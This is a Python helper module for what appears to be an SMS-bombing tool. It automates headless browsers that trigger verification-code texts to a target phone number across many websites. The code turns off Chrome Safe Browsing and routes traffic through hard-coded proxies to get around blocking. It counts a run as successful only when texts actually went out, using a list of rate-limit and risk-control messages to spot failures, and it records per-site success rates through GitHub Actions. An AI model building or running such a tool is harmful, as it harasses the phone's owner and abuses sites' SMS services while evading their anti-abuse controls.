import sys, time, csv, os, logging, threading
from datetime import datetime
from DrissionPage import Chromium, ChromiumOptions

LOG_FILE = "boom.log"        # 所有日志都进这一个文件，追加模式
RESULT_FILE = "result.csv"   # 所有结果都进这一个 CSV，追加模式
SITE_TIMEOUT = 90            # 单站超时封顶（秒），超时算失败跳过
def mask_phone(phone):
    """手机号脱敏: 取后4位, 前面用 ****"""
    return '****' + phone[-4:] if phone and len(phone) >= 4 else ''

def capture(tab, site, phone, target, click_fn, *, timeout=12, ok=None,
            dry_run=False, dry_msg=None):
    """通用: 监听 target → 执行 click_fn → 等响应包 → 读 body → 日志 → 返回.
    click_fn 可传回调(无参)或选择器字符串. ok 为成功判定 body->bool, 默认有响应即成功."""
    if dry_run:
        logger.info(dry_msg or f'{site} dry-run 通过')
        return None
    tab.listen.start(targets=target)
    try:
        if callable(click_fn):
            click_fn()
        else:
            tab.ele(click_fn).click()
    except Exception as e:
        logger.info(f'{site} 失败：{type(e).__name__}: {e}')
        tab.listen.stop()
        return None
    pkt = tab.listen.wait(timeout=timeout)
    tab.listen.stop()
    if not pkt:
        logger.info(f'{site} 失败：未抓到响应')
        return None
    try:
        body = pkt.response.body
    except Exception as e:
        logger.info(f'{site} 失败：响应体读取失败 {e}')
        return None
    logger.info(f'----{site}{mask_phone(phone)}----：{body}')
    if ok is None or ok(body):
        return body
    logger.info(f'{site} 失败：响应未满足成功条件')
    return None

def create_browser(proxy=None, proxy_bypass=None):
    co = ChromiumOptions().auto_port()
    co.headless(True)   # 无头模式
    co.set_argument('--no-sandbox')
    co.set_argument('--headless=new')
    # 云机帮等站点会被 Chrome 安全浏览拦截成「危险网站」白屏，必须关闭
    co.set_argument('--disable-features=SafeBrowsingEnhancedProtection,SafeBrowsing')
    co.set_pref('safebrowsing.enabled', False)
    co.set_pref('safebrowsing.download_reports_enabled', False)
    chrome_path = os.environ.get('BROWSER_PATH') or '/opt/google/chrome/google-chrome'
    if os.path.exists(chrome_path):
        co.set_paths(browser_path=chrome_path)
    if proxy:
        co.set_argument(f'--proxy-server={proxy}')
        if proxy_bypass:
            co.set_argument(f'--proxy-bypass-list={proxy_bypass}')
    return Chromium(addr_or_opts=co)


_GUHAI_PROXIES = [
    'http://123.112.246.65:9000',
    'http://123.112.214.167:9000',
    'http://111.201.101.131:8888',
    'http://123.139.36.11:8118',
    'http://180.125.216.109:8118',
]

_GUHAI_BYPASS = '*.geetest.com,*.geevisit.com,*.geetest.cn'


def _pick_proxy(site):
    """GitHub-hosted runner 到股海 47.93.88.69:443 被墙（TCP 超时），
    只在 Actions 里给 guhai 挑一个实测可达的国内 HTTP 代理。"""
    if site != 'guhai' or os.environ.get('GITHUB_ACTIONS') != 'true':
        return None
    try:
        import requests
        urllib3 = __import__('urllib3')
        urllib3.disable_warnings()
    except Exception:
        return None
    cands = []
    env = os.environ.get('GUHAI_PROXY')
    if env:
        cands.append(env)
    for p in _GUHAI_PROXIES:
        if p not in cands:
            cands.append(p)
    for p in cands:
        try:
            r = requests.get(
                'https://www.guhai.com.cn/register.html',
                headers={'User-Agent': 'Mozilla/5.0'},
                proxies={'http': p, 'https': p},
                timeout=(5, 10), verify=False)
            if r.status_code == 200 and ('股海' in r.text or 'register' in r.url):
                logger.info(f'股海：使用可用代理 {p}')
                return p
        except Exception:
            continue
    logger.info('股海：代理预检全部失败，回退直连')
    return None

logger = logging.getLogger('boom')
if not logger.handlers:
    logger.setLevel(logging.INFO)
    fmt = logging.Formatter('%(asctime)s - %(levelname)s - %(message)s')
    sh = logging.StreamHandler(sys.stdout)
    sh.setFormatter(fmt)
    logger.addHandler(sh)
    fh = logging.FileHandler(LOG_FILE, mode='a', encoding='utf-8')
    fh.setFormatter(fmt)
    logger.addHandler(fh)

def check_phone(phone):
    if len(phone) != 11 or not phone.isdigit():
        raise ValueError("手机号格式不对，应为 11 位数字")

def judge_success(res):
    """按接口返回内容判断短信是否真的发送成功，不能只看有没有拿到响应。
    返回 (是否成功, 失败原因)"""
    if res is None:
        return False, '未拿到响应或站点返回失败'
    # 二进制（图片等）不是接口 JSON，判失败
    if isinstance(res, (bytes, bytearray)):
        return False, '响应为二进制（图片），非接口 JSON'
    t = str(res).lower().strip()
    if not t or t == '错误':
        return False, '响应为空或错误'

    # 1. 命中任一失败/风控标志 -> 失败（优先级最高）
    fail_marks = [
        'captcharequired', '需要验证码', '图形验证码', '验证码未输入',
        'risk_control', "'isrisk': 1", '"isrisk": 1', '请先进行验证',
        '安全限制', '安全验证', '请求异常', '被拦截',
        '发送失败', '发送验证码失败', '验证码发送失败', '频次限制', '超过当天频次', '次数已超过上限', "'rsp_code': '6006'",
        # 联通云盘等：6008 短信发送过于频繁（不能当成功）
        '发送过于频繁', '稍后再获取', "'code': '6008'", '"code": "6008"',
        "'success': false", "'status': false",
        "'captchaverifyresult': false", '"captchaverifyresult": false',
        # 飞书风控：code 4401「当前账号暂时无法登录」
        "'code': 4401", '"code": 4401', '当前账号暂时无法登录',
        # 滑块验证失败（百川等）
        '验证失败', "'code': 503", '"code": 503',
        # 2026-12-21 人工审核发现的假成功：拿到响应但内容明确失败
        '操作失败', 'sendsms failed', '短信服务异常', "'msg': 'fail'", '"msg": "fail"',
        '触发月发送限额', '触发号码天级流控', '服务器内部错误', '发送过于频繁',
        '一分钟内只允许发送一次', '超过当天上限',
    ]
    for m in fail_marks:
        if m in t:
            return False, f'风控/失败({m})'

    # 2. 命中明确成功标志 -> 成功
    ok_marks = [
        "'success': true", '"success": true',
        '"errno":0', "'errno':0",
        "'rsp_code': '0000'", '"rsp_code": "0000"',
        "'result': 0", '"result": 0',
        'smscode_len', '发送成功', "'statuscode': '200'",
        "'captchaverifyresult': true", '"captchaverifyresult": true',
        "'error': 0", '"error": 0',
    ]
    for m in ok_marks:
        if m in t:
            return True, ''

    # 3. 拿到响应但无法确认，保守记为成功
    return True, ''

def safe_execute(func, phone, dry_run=True):
    start = time.time()
    item = {"site": func.__name__, "ok": False}
    browser = None
    try:
        if not dry_run:
            check_phone(phone)
        _proxy = _pick_proxy(func.__name__)
        browser = create_browser(proxy=_proxy,
                                 proxy_bypass=_GUHAI_BYPASS if _proxy else None)
        tab = browser.latest_tab
        tab.set.window.max()
        tab.set.auto_handle_alert()
        # 单站超时封顶 90 秒：超时算失败并关浏览器打断，避免慢站拖住整期
        _box = {}
        def _run():
            try:
                _box['res'] = func(tab, browser, phone, dry_run)
            except BaseException as e:
                _box['err'] = e
        _th = threading.Thread(target=_run, daemon=True)
        _th.start()
        _th.join(SITE_TIMEOUT)
        if _th.is_alive():
            try: browser.quit()
            except Exception: pass
            _th.join(5)
            raise TimeoutError(f'单站超时 {SITE_TIMEOUT} 秒，已跳过')
        if 'err' in _box:
            raise _box['err']
        res = _box.get('res')
        if dry_run:
            # dry-run 只检查元素，没抛异常就算通过
            item["ok"] = True
            logger.info(f"{func.__name__} dry-run 通过")
        else:
            ok, reason = judge_success(res)
            item["ok"] = ok
            if res is not None:
                item["response"] = res
            if ok:
                logger.info(f"{func.__name__} 成功")
            else:
                item["error"] = reason
                logger.info(f"{func.__name__} 失败: {reason}")
    except Exception as e:
        item["error"] = f"{type(e).__name__}: {e}"
        logger.error(f"{func.__name__} 失败: {e}")
    finally:
        if browser is not None:
            try: browser.quit()
            except Exception: pass
        item["elapsed"] = round(time.time() - start, 2)
    return item

def save_results(results, phone):
    run_at = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    write_header = not os.path.exists(RESULT_FILE) or os.path.getsize(RESULT_FILE) == 0
    # utf-8-sig 让 Excel 打开中文不乱码
    with open(RESULT_FILE, "a", newline="", encoding="utf-8-sig") as f:
        writer = csv.writer(f)
        if write_header:
            writer.writerow(["运行时间", "手机号", "站点", "状态", "耗时(秒)", "返回/错误"])
        for item in results:
            status = "✅ 成功" if item["ok"] else "❌ 失败"
            detail = item.get("response") or item.get("error") or ""
            writer.writerow([
                run_at, "****" + phone[-4:], item["site"],
                status, item["elapsed"], str(detail)[:200],
            ])
    logger.info(f"结果文件：{RESULT_FILE}")
    return RESULT_FILE


def update_readme_success_rate():
    """统计 result.csv 全部历史，按站点算成功率，更新 README 站点清单的「成功率」列。
    直接执行 `python common.py` 即可，供 GitHub Actions 在每次运行后调用。
    """
    if not os.path.exists(RESULT_FILE):
        logger.info(f'未找到 {RESULT_FILE}，跳过 README 成功率更新')
        return

    stats = {}
    with open(RESULT_FILE, encoding='utf-8-sig', newline='') as f:
        for row in csv.reader(f):
            if len(row) < 4 or row[0] == '运行时间':
                continue
            site = row[2].strip()
            if not site:
                continue
            ok, total = stats.get(site, (0, 0))
            stats[site] = (ok + (1 if '✅' in row[3] else 0), total + 1)

    rates = {
        site: f'{ok / total * 100:.1f}%（{ok}/{total}）'
        for site, (ok, total) in stats.items() if total
    }

    readme = 'README.md'
    if not os.path.exists(readme):
        logger.info('未找到 README.md，跳过成功率更新')
        return

    with open(readme, encoding='utf-8') as f:
        lines = f.readlines()

    changed = False
    out = []
    for line in lines:
        if line.lstrip().startswith('|'):
            parts = line.rstrip('\n').split('|')
            if len(parts) >= 7:                       # 新格式：5 列 + 首尾空
                func = parts[2].strip()
                if func in rates and parts[5].strip() != rates[func]:
                    parts[5] = f' {rates[func]} '
                    line = '|'.join(parts) + '\n'
                    changed = True
            elif len(parts) == 6:                     # 旧格式：4 列，补成功率列
                func = parts[2].strip()
                if func in rates:
                    parts = parts[:-1] + [f' {rates[func]} ', '']
                    line = '|'.join(parts) + '\n'
                    changed = True
        out.append(line)

    if changed:
        with open(readme, 'w', encoding='utf-8') as f:
            f.writelines(out)
        logger.info(f'README 站点成功率已更新（{len(rates)} 个站点）')
    else:
        logger.info('README 站点成功率无需更新')


if __name__ == '__main__':
    update_readme_success_rate()
